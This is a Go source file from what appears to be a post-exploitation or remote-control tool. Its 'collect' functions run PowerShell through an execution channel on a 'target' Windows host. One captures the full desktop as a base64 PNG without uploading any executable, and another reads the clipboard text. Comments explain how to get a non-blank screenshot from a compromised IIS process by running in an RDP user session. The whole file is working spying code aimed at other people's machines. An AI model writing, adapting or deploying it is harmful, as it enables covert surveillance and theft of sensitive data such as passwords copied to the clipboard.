package collect

import (
	"bytes"
	"context"
	"encoding/base64"
	"errors"
	"image"
	"image/png"
	"strings"
)

// Screenshot 截取目标当前桌面（Windows），返回 PNG 的 base64。
// 走 PowerShell + System.Drawing，无需上传任何 exe。
func Screenshot(ctx context.Context, run Runner) (string, error) {
	if run == nil {
		return "", errors.New("执行通道不可用")
	}
	script := `Add-Type -AssemblyName System.Windows.Forms; Add-Type -AssemblyName System.Drawing;` +
		`$b=[System.Windows.Forms.SystemInformation]::VirtualScreen;` +
		`$bmp=New-Object System.Drawing.Bitmap $b.Width,$b.Height;` +
		`$g=[System.Drawing.Graphics]::FromImage($bmp);` +
		`$g.CopyFromScreen($b.Left,$b.Top,0,0,$b.Size);` +
		`$ms=New-Object System.IO.MemoryStream;` +
		`$bmp.Save($ms,[System.Drawing.Imaging.ImageFormat]::Png);` +
		`[Convert]::ToBase64String($ms.ToArray())`
	out := strings.TrimSpace(clean(run(ctx, powershellCmd(script))))
	out = strings.NewReplacer("\n", "", "\r", "", "\t", "", " ", "").Replace(out)
	raw, err := base64.StdEncoding.DecodeString(out)
	if err != nil {
		return "", errors.New("截图失败：目标未返回图片（可能无桌面会话或 PowerShell 被拦截）")
	}
	if !bytes.HasPrefix(raw, []byte{0x89, 'P', 'N', 'G'}) {
		return "", errors.New("截图失败：返回内容不是 PNG")
	}
	img, err := png.Decode(bytes.NewReader(raw))
	if err != nil {
		return "", errors.New("截图失败：PNG 解码失败")
	}
	if looksBlank(img) {
		return "", errors.New("截图是纯色/黑屏：目标没有可见桌面会话（IIS 等服务进程运行在 Session 0；需在 RDP 登录用户会话中运行才有画面）")
	}
	return out, nil
}

// looksBlank 抽样检查画面是否整块同色（Session 0 抓屏的典型表现）。
func looksBlank(img image.Image) bool {
	b := img.Bounds()
	if b.Dx() < 16 || b.Dy() < 16 {
		return true
	}
	r0, g0, bl0, _ := img.At(b.Min.X, b.Min.Y).RGBA()
	for gx := 0; gx < 16; gx++ {
		for gy := 0; gy < 16; gy++ {
			x := b.Min.X + b.Dx()*gx/15
			y := b.Min.Y + b.Dy()*gy/15
			r, g, bl, _ := img.At(x, y).RGBA()
			if r != r0 || g != g0 || bl != bl0 {
				return false
			}
		}
	}
	return true
}

// Clipboard 读取目标剪贴板文本（Windows）。
func Clipboard(ctx context.Context, run Runner) (string, error) {
	if run == nil {
		return "", errors.New("执行通道不可用")
	}
	script := `$t=Get-Clipboard -Raw -Format Text -ErrorAction SilentlyContinue; if($t){$t}`
	out := clean(run(ctx, powershellCmd(script)))
	if strings.TrimSpace(out) == "" {
		return "", errors.New("剪贴板为空或读取被限制")
	}
	return clip(out, 256*1024), nil
}
